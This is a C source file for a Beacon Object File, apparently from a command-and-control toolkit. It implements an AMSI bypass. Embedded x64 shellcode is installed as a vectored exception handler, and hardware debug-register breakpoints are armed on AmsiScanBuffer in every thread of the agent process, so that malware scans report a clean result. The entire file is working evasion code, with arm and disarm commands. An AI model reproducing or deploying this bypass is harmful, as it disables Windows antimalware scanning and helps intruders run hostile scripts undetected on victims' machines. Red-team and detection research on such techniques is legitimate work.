/*
 * bof-amsi-hwbp [off]
 *
 * AMSI bypass using x64 hardware execution breakpoints instead of modifying
 * amsi.dll in memory.  This is intentionally separate from bof-amsipatch:
 * the inline 3-byte patch stays untouched.
 *
 * The BOF installs a persistent vectored exception handler in an executable
 * page that it owns, then arms one of the thread's Dr0-Dr3 debug registers
 * with amsi!AmsiScanBuffer.  When a covered thread calls AmsiScanBuffer, the
 * CPU raises STATUS_SINGLE_STEP before the first instruction executes.  The
 * handler writes AMSI_RESULT_CLEAN to the fifth argument, sets RAX=S_OK and
 * resumes at a one-byte ret stub so the original return address and (when
 * enabled) the CET shadow stack unwind normally.
 *
 * Hardware breakpoints are per-thread.  The default mode arms every thread
 * currently in the Beacon process; threads created later are not inherited
 * and need another run.  "off" disarms all threads and removes the VEH.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#define AMSI_HWBP_KEY      "AdaptixBOFKit.AmsiHwbp.State"
#define AMSI_HWBP_MAGIC    0x50425741UL  /* 'AWBP' */
#define AMSI_HWBP_VERSION  1UL
#define AMSI_HWBP_PAGE     4096

/*
 * Position-independent x64 VEH stub, assembled from:
 *
 *   endbr64
 *   mov rax, [rcx]                  ; ExceptionRecord
 *   test rax, rax
 *   jz .search
 *   cmp dword [rax], 0x80000004     ; EXCEPTION_SINGLE_STEP
 *   jne .search
 *   mov rdx, [rcx+8]                ; ContextRecord
 *   test rdx, rdx
 *   jz .search
 *   mov r9, [rdx+0xf8]              ; Rip
 *   mov r8, [rdx+0x70]              ; Dr7
 *   test r8d, 0x03                  ; slot 0 enabled?
 *   jz .slot1
 *   cmp r9, [rdx+0x48]              ; Rip == Dr0?
 *   je .hit
 * .slot1: ... same for Dr1/Dr2/Dr3 masks 0x0c/0x30/0xc0 ...
 * .hit:
 *   mov rax, [rdx+0x98]             ; Rsp
 *   test rax, rax
 *   jz .search
 *   mov r10, [rax+0x28]             ; 5th argument: AMSI_RESULT *result
 *   test r10, r10
 *   jz .no_result
 *   mov dword [r10], 1              ; AMSI_RESULT_CLEAN
 * .no_result:
 *   and qword [rdx+0x68], -16       ; clear Dr6 B0-B3
 *   mov qword [rdx+0x78], 0         ; RAX = S_OK
 *   lea rax, [rel ret_stub]
 *   mov [rdx+0xf8], rax             ; resume at ret stub
 *   mov eax, -1                     ; EXCEPTION_CONTINUE_EXECUTION
 *   ret
 * .search:
 *   xor eax, eax                    ; EXCEPTION_CONTINUE_SEARCH
 *   ret
 * ret_stub:
 *   ret
 *
 * CONTEXT offsets used above are fixed for x64 Windows:
 *   Dr0=0x48, Dr1=0x50, Dr2=0x58, Dr3=0x60, Dr6=0x68, Dr7=0x70,
 *   Rax=0x78, Rsp=0x98, Rip=0xf8.
 * The final byte is the ret stub and AMSI_HWBP_RET_OFFSET points at it.
 */
static const unsigned char amsi_hwbp_stub[] = {
    0xf3, 0x0f, 0x1e, 0xfa, 0x48, 0x8b, 0x01, 0x48, 0x85, 0xc0, 0x0f, 0x84,
    0x9d, 0x00, 0x00, 0x00, 0x81, 0x38, 0x04, 0x00, 0x00, 0x80, 0x0f, 0x85,
    0x91, 0x00, 0x00, 0x00, 0x48, 0x8b, 0x51, 0x08, 0x48, 0x85, 0xd2, 0x0f,
    0x84, 0x84, 0x00, 0x00, 0x00, 0x4c, 0x8b, 0x8a, 0xf8, 0x00, 0x00, 0x00,
    0x4c, 0x8b, 0x42, 0x70, 0x41, 0xf7, 0xc0, 0x03, 0x00, 0x00, 0x00, 0x74,
    0x06, 0x4c, 0x3b, 0x4a, 0x48, 0x74, 0x2d, 0x41, 0xf7, 0xc0, 0x0c, 0x00,
    0x00, 0x00, 0x74, 0x06, 0x4c, 0x3b, 0x4a, 0x50, 0x74, 0x1e, 0x41, 0xf7,
    0xc0, 0x30, 0x00, 0x00, 0x00, 0x74, 0x06, 0x4c, 0x3b, 0x4a, 0x58, 0x74,
    0x0f, 0x41, 0xf7, 0xc0, 0xc0, 0x00, 0x00, 0x00, 0x74, 0x43, 0x4c, 0x3b,
    0x4a, 0x60, 0x75, 0x3d, 0x48, 0x8b, 0x82, 0x98, 0x00, 0x00, 0x00, 0x48,
    0x85, 0xc0, 0x74, 0x31, 0x4c, 0x8b, 0x50, 0x28, 0x4d, 0x85, 0xd2, 0x74,
    0x07, 0x41, 0xc7, 0x02, 0x01, 0x00, 0x00, 0x00, 0x48, 0x83, 0x62, 0x68,
    0xf0, 0x48, 0xc7, 0x42, 0x78, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8d, 0x05,
    0x10, 0x00, 0x00, 0x00, 0x48, 0x89, 0x82, 0xf8, 0x00, 0x00, 0x00, 0xb8,
    0xff, 0xff, 0xff, 0xff, 0xc3, 0x31, 0xc0, 0xc3, 0xc3
};

#define AMSI_HWBP_RET_OFFSET ((ULONG_PTR)(sizeof(amsi_hwbp_stub) - 1))

typedef struct _AMSI_HWBP_STATE {
    ULONG      magic;
    ULONG      version;
    DWORD      pid;
    DWORD      reserved;
    ULONG_PTR  target;
    ULONG_PTR  handler;
    PVOID      veh;
} AMSI_HWBP_STATE;

typedef struct _THREAD_ARM_RESULT {
    int   total;
    int   armed;
    int   already;
    int   skipped;
    int   failed;
    DWORD first_err;
} THREAD_ARM_RESULT;

typedef struct _THREAD_DISARM_RESULT {
    int   total;
    int   disarmed;
    int   untouched;
    int   skipped;
    int   failed;
    DWORD first_err;
} THREAD_DISARM_RESULT;

static ULONG_PTR dr_get(const CONTEXT *ctx, int slot)
{
    switch (slot) {
    case 0: return ctx->Dr0;
    case 1: return ctx->Dr1;
    case 2: return ctx->Dr2;
    default: return ctx->Dr3;
    }
}

static void dr_set(CONTEXT *ctx, int slot, ULONG_PTR value)
{
    switch (slot) {
    case 0: ctx->Dr0 = value; break;
    case 1: ctx->Dr1 = value; break;
    case 2: ctx->Dr2 = value; break;
    default: ctx->Dr3 = value; break;
    }
}

static AMSI_HWBP_STATE *state_get(void)
{
    AMSI_HWBP_STATE *s = (AMSI_HWBP_STATE *)BeaconGetValue(AMSI_HWBP_KEY);

    if (!s)
        return NULL;
    if (s->magic != AMSI_HWBP_MAGIC || s->version != AMSI_HWBP_VERSION ||
        s->pid != KERNEL32$GetCurrentProcessId() ||
        !s->handler || !s->veh)
        return NULL;
    return s;
}

static AMSI_HWBP_STATE *state_create(ULONG_PTR target)
{
    AMSI_HWBP_STATE *s;
    unsigned char *page;
    PVOID veh;
    DWORD old = 0;
    DWORD err = 0;

    s = (AMSI_HWBP_STATE *)KERNEL32$VirtualAlloc(NULL, sizeof(*s),
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!s) {
        err = KERNEL32$GetLastError();
        bof_error_win32("VirtualAlloc(hwbp state)", err,
                        "cannot allocate the persistent breakpoint state");
        return NULL;
    }

    page = (unsigned char *)KERNEL32$VirtualAlloc(NULL, AMSI_HWBP_PAGE,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!page) {
        err = KERNEL32$GetLastError();
        bof_error_win32("VirtualAlloc(hwbp handler)", err,
                        "cannot allocate the persistent VEH page");
        KERNEL32$VirtualFree(s, 0, MEM_RELEASE);
        return NULL;
    }

    bof_memzero(s, sizeof(*s));
    bof_memcpy(page, amsi_hwbp_stub, (unsigned int)sizeof(amsi_hwbp_stub));

    if (!KERNEL32$VirtualProtect(page, AMSI_HWBP_PAGE, PAGE_EXECUTE_READ, &old)) {
        err = KERNEL32$GetLastError();
        bof_error_win32("VirtualProtect(hwbp handler)", err,
                        "cannot make the VEH page executable");
        KERNEL32$VirtualFree(page, 0, MEM_RELEASE);
        KERNEL32$VirtualFree(s, 0, MEM_RELEASE);
        return NULL;
    }
    (void)KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(), page,
                                         sizeof(amsi_hwbp_stub));

    veh = KERNEL32$AddVectoredExceptionHandler(1,
            (PVECTORED_EXCEPTION_HANDLER)page);
    if (!veh) {
        err = KERNEL32$GetLastError();
        bof_error_win32("AddVectoredExceptionHandler", err,
                        "cannot install the AMSI hardware breakpoint handler");
        KERNEL32$VirtualFree(page, 0, MEM_RELEASE);
        KERNEL32$VirtualFree(s, 0, MEM_RELEASE);
        return NULL;
    }

    s->magic = AMSI_HWBP_MAGIC;
    s->version = AMSI_HWBP_VERSION;
    s->pid = KERNEL32$GetCurrentProcessId();
    s->target = target;
    s->handler = (ULONG_PTR)page;
    s->veh = veh;

    if (!BeaconAddValue(AMSI_HWBP_KEY, s)) {
        bof_error_text("BeaconAddValue(amsi hwbp state)",
                       "cannot persist the VEH state across BOF calls");
        KERNEL32$RemoveVectoredExceptionHandler(veh);
        KERNEL32$VirtualFree(page, 0, MEM_RELEASE);
        KERNEL32$VirtualFree(s, 0, MEM_RELEASE);
        return NULL;
    }
    return s;
}

static void state_destroy(AMSI_HWBP_STATE *s)
{
    if (!s)
        return;
    if (s->veh)
        (void)KERNEL32$RemoveVectoredExceptionHandler(s->veh);
    if (s->handler)
        (void)KERNEL32$VirtualFree((LPVOID)s->handler, 0, MEM_RELEASE);
    s->magic = 0;
    (void)KERNEL32$VirtualFree(s, 0, MEM_RELEASE);
}

static int arm_one_thread(DWORD tid, ULONG_PTR target, DWORD *err)
{
    HANDLE h;
    int close_handle = 0;
    int suspended = 0;
    CONTEXT ctx;
    int i, slot = -1;
    int result = 0;

    *err = 0;
    if (tid == KERNEL32$GetCurrentThreadId()) {
        h = KERNEL32$GetCurrentThread();
    } else {
        h = KERNEL32$OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT |
                                THREAD_SUSPEND_RESUME, FALSE, tid);
        if (!h) {
            *err = KERNEL32$GetLastError();
            return 0;
        }
        close_handle = 1;
        if (KERNEL32$SuspendThread(h) == (DWORD)-1) {
            *err = KERNEL32$GetLastError();
            KERNEL32$CloseHandle(h);
            return 0;
        }
        suspended = 1;
    }

    bof_memzero(&ctx, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!KERNEL32$GetThreadContext(h, &ctx)) {
        *err = KERNEL32$GetLastError();
        goto out;
    }

    for (i = 0; i < 4; i++) {
        ULONG_PTR enabled = (ctx.Dr7 >> (i * 2)) & 3;
        ULONG_PTR dr = dr_get(&ctx, i);

        if (dr == target && enabled != 0) {
            result = 2;
            goto out;
        }
        if (enabled == 0 && slot < 0)
            slot = i;
    }
    if (slot < 0) {
        result = -1; /* all four debug registers already in use */
        goto out;
    }

    /* Clear RWn/LENn (execute, length 1), then enable local slot. */
    ctx.Dr7 &= ~(((ULONG_PTR)0xF) << (16 + slot * 4));
    ctx.Dr7 &= ~(((ULONG_PTR)0x3) << (slot * 2));
    ctx.Dr7 |= ((ULONG_PTR)0x1) << (slot * 2);
    ctx.Dr6 = 0;
    dr_set(&ctx, slot, target);

    if (!KERNEL32$SetThreadContext(h, &ctx)) {
        *err = KERNEL32$GetLastError();
        result = 0;
        goto out;
    }
    result = 1;

out:
    if (suspended)
        (void)KERNEL32$ResumeThread(h);
    if (close_handle)
        KERNEL32$CloseHandle(h);
    return result;
}

static void account_arm(THREAD_ARM_RESULT *res, int rc, DWORD err)
{
    if (rc == 1) {
        res->armed++;
    } else if (rc == 2) {
        res->already++;
    } else if (rc == -1) {
        res->skipped++;
    } else {
        res->failed++;
        if (!res->first_err)
            res->first_err = err;
    }
}

static void arm_all_threads(ULONG_PTR target, THREAD_ARM_RESULT *res)
{
    HANDLE snap;
    THREADENTRY32 te;
    DWORD pid = KERNEL32$GetCurrentProcessId();

    bof_memzero(res, sizeof(*res));
    snap = KERNEL32$CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        DWORD err = KERNEL32$GetLastError();
        DWORD aerr = 0;
        int rc;

        res->total = 1;
        rc = arm_one_thread(KERNEL32$GetCurrentThreadId(), target, &aerr);
        account_arm(res, rc, aerr);
        bof_error_win32("CreateToolhelp32Snapshot(threads)", err,
                        "falling back to the current agent thread");
        return;
    }

    bof_memzero(&te, sizeof(te));
    te.dwSize = sizeof(te);
    if (KERNEL32$Thread32First(snap, &te)) {
        do {
            DWORD aerr = 0;
            int rc;

            if (te.th32OwnerProcessID != pid)
                continue;
            res->total++;
            rc = arm_one_thread(te.th32ThreadID, target, &aerr);
            account_arm(res, rc, aerr);
        } while (KERNEL32$Thread32Next(snap, &te));
    }
    KERNEL32$CloseHandle(snap);
}

static int disarm_one_thread(DWORD tid, ULONG_PTR target, DWORD *err)
{
    HANDLE h;
    int close_handle = 0;
    int suspended = 0;
    CONTEXT ctx;
    int i, found = 0;
    int result = 0;

    *err = 0;
    if (tid == KERNEL32$GetCurrentThreadId()) {
        h = KERNEL32$GetCurrentThread();
    } else {
        h = KERNEL32$OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT |
                                THREAD_SUSPEND_RESUME, FALSE, tid);
        if (!h) {
            *err = KERNEL32$GetLastError();
            if (*err == ERROR_INVALID_PARAMETER || *err == 1168)
                return -2; /* thread already exited */
            return 0;
        }
        close_handle = 1;
        if (KERNEL32$SuspendThread(h) == (DWORD)-1) {
            *err = KERNEL32$GetLastError();
            KERNEL32$CloseHandle(h);
            if (*err == ERROR_INVALID_PARAMETER || *err == 1168)
                return -2;
            return 0;
        }
        suspended = 1;
    }

    bof_memzero(&ctx, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!KERNEL32$GetThreadContext(h, &ctx)) {
        *err = KERNEL32$GetLastError();
        goto out;
    }

    for (i = 0; i < 4; i++) {
        if (dr_get(&ctx, i) == target) {
            dr_set(&ctx, i, 0);
            ctx.Dr7 &= ~(((ULONG_PTR)0x3) << (i * 2));
            ctx.Dr7 &= ~(((ULONG_PTR)0xF) << (16 + i * 4));
            found = 1;
        }
    }
    if (!found) {
        result = 2;
        goto out;
    }

    ctx.Dr6 &= ~((ULONG_PTR)0xF);
    if (!KERNEL32$SetThreadContext(h, &ctx)) {
        *err = KERNEL32$GetLastError();
        result = 0;
        goto out;
    }
    result = 1;

out:
    if (suspended)
        (void)KERNEL32$ResumeThread(h);
    if (close_handle)
        KERNEL32$CloseHandle(h);
    return result;
}

static void account_disarm(THREAD_DISARM_RESULT *res, int rc, DWORD err)
{
    if (rc == 1) {
        res->disarmed++;
    } else if (rc == 2) {
        res->untouched++;
    } else if (rc == -2) {
        res->skipped++;
    } else {
        res->failed++;
        if (!res->first_err)
            res->first_err = err;
    }
}

static void disarm_all_threads(ULONG_PTR target, THREAD_DISARM_RESULT *res)
{
    HANDLE snap;
    THREADENTRY32 te;
    DWORD pid = KERNEL32$GetCurrentProcessId();

    bof_memzero(res, sizeof(*res));
    snap = KERNEL32$CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        DWORD err = KERNEL32$GetLastError();
        DWORD derr = 0;
        int rc;

        res->total = 1;
        rc = disarm_one_thread(KERNEL32$GetCurrentThreadId(), target, &derr);
        account_disarm(res, rc, derr);
        bof_error_win32("CreateToolhelp32Snapshot(threads)", err,
                        "falling back to the current agent thread");
        return;
    }

    bof_memzero(&te, sizeof(te));
    te.dwSize = sizeof(te);
    if (KERNEL32$Thread32First(snap, &te)) {
        do {
            DWORD derr = 0;
            int rc;

            if (te.th32OwnerProcessID != pid)
                continue;
            res->total++;
            rc = disarm_one_thread(te.th32ThreadID, target, &derr);
            account_disarm(res, rc, derr);
        } while (KERNEL32$Thread32Next(snap, &te));
    }
    KERNEL32$CloseHandle(snap);
}

void go(char *args, int alen)
{
    datap parser;
    char *action = "arm";
    int action_len = 0;
    int off = 0;
    HMODULE amsi;
    FARPROC fn;
    ULONG_PTR target;
    AMSI_HWBP_STATE *state;
    THREAD_ARM_RESULT ar;
    int fresh = 0;

    if (args && alen > 0) {
        BeaconDataParse(&parser, args, alen);
        action = BeaconDataExtract(&parser, &action_len);
        if (!action || !action[0])
            action = "arm";
    }

    if (bof_stricmp(action, "off") == 0 ||
        bof_stricmp(action, "disarm") == 0) {
        off = 1;
    } else if (bof_stricmp(action, "arm") != 0 &&
               bof_stricmp(action, "on") != 0) {
        BeaconPrintf(CALLBACK_ERROR, "usage: amsi-hwbp [arm|off]\n");
        return;
    }

    state = state_get();

    if (off) {
        THREAD_DISARM_RESULT dr;

        if (!state) {
            BeaconPrintf(CALLBACK_ERROR,
                         "[-] AMSI hardware breakpoint is not installed\n");
            return;
        }

        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] disarming AMSI hardware breakpoint at %p\n",
                     (void *)state->target);
        disarm_all_threads(state->target, &dr);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "    threads : %d/%d disarmed (%d untouched, %d gone, %d failed)\n",
                     dr.disarmed, dr.total, dr.untouched, dr.skipped,
                     dr.failed);
        if (dr.failed > 0) {
            if (dr.first_err)
                bof_error_win32("SetThreadContext(disarm)", dr.first_err,
                                "keeping the VEH installed so an armed thread cannot take an unhandled #DB; retry off");
            else
                bof_error_text("SetThreadContext(disarm)",
                               "keeping the VEH installed; retry off");
            return;
        }

        (void)BeaconRemoveValue(AMSI_HWBP_KEY);
        state_destroy(state);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] AMSI hardware breakpoint disabled\n");
        return;
    }

    amsi = KERNEL32$GetModuleHandleA("amsi.dll");
    if (!amsi) {
        amsi = KERNEL32$LoadLibraryA("amsi.dll");
        if (!amsi) {
            bof_error_win32("LoadLibraryA(amsi.dll)", KERNEL32$GetLastError(),
                            "cannot load the AMSI runtime in this process");
            return;
        }
    }
    fn = KERNEL32$GetProcAddress(amsi, "AmsiScanBuffer");
    if (!fn) {
        bof_error_text("GetProcAddress(AmsiScanBuffer)",
                       "export not found in amsi.dll");
        return;
    }
    target = (ULONG_PTR)fn;

    if (state && state->target != target) {
        THREAD_DISARM_RESULT old;

        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] AMSI target changed from %p to %p; moving breakpoint\n",
                     (void *)state->target, (void *)target);
        disarm_all_threads(state->target, &old);
        if (old.failed > 0) {
            if (old.first_err)
                bof_error_win32("SetThreadContext(old target)", old.first_err,
                                "some threads still point at the old AmsiScanBuffer; keeping the handler in place");
            else
                bof_error_text("SetThreadContext(old target)",
                               "some threads still point at the old AmsiScanBuffer");
            return;
        }
        state->target = target;
    }

    if (!state) {
        (void)BeaconRemoveValue(AMSI_HWBP_KEY);
        state = state_create(target);
        if (!state)
            return;
        fresh = 1;
    }

    arm_all_threads(target, &ar);

    if (fresh && ar.armed + ar.already == 0) {
        BeaconPrintf(CALLBACK_ERROR,
                     "[-] no process thread could be armed with the AMSI hardware breakpoint\n");
        if (ar.failed > 0) {
            if (ar.first_err)
                bof_error_win32("SetThreadContext(arm)", ar.first_err,
                                "debug-register context update failed");
            else
                bof_error_text("SetThreadContext(arm)",
                               "debug-register context update failed");
        }
        (void)BeaconRemoveValue(AMSI_HWBP_KEY);
        state_destroy(state);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] AMSI hardware breakpoint installed\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "    target  : amsi!AmsiScanBuffer at %p\n",
                 (void *)target);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "    handler : VEH %p + ret stub at +0x%lx\n",
                 (void *)state->handler,
                 (unsigned long)AMSI_HWBP_RET_OFFSET);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "    threads : %d/%d covered (%d new, %d already, %d no slot, %d failed)\n",
                 ar.armed + ar.already, ar.total, ar.armed, ar.already,
                 ar.skipped, ar.failed);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "    scope   : PID %lu; per-thread, new threads need another run\n",
                 (unsigned long)KERNEL32$GetCurrentProcessId());
    if (ar.failed > 0) {
        if (ar.first_err)
            bof_error_win32("SetThreadContext(arm)", ar.first_err,
                            "some threads could not be armed; the current thread may still be covered");
        else
            bof_error_text("SetThreadContext(arm)",
                           "some threads could not be armed");
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "    disable : bof-amsi-hwbp off\n");
}
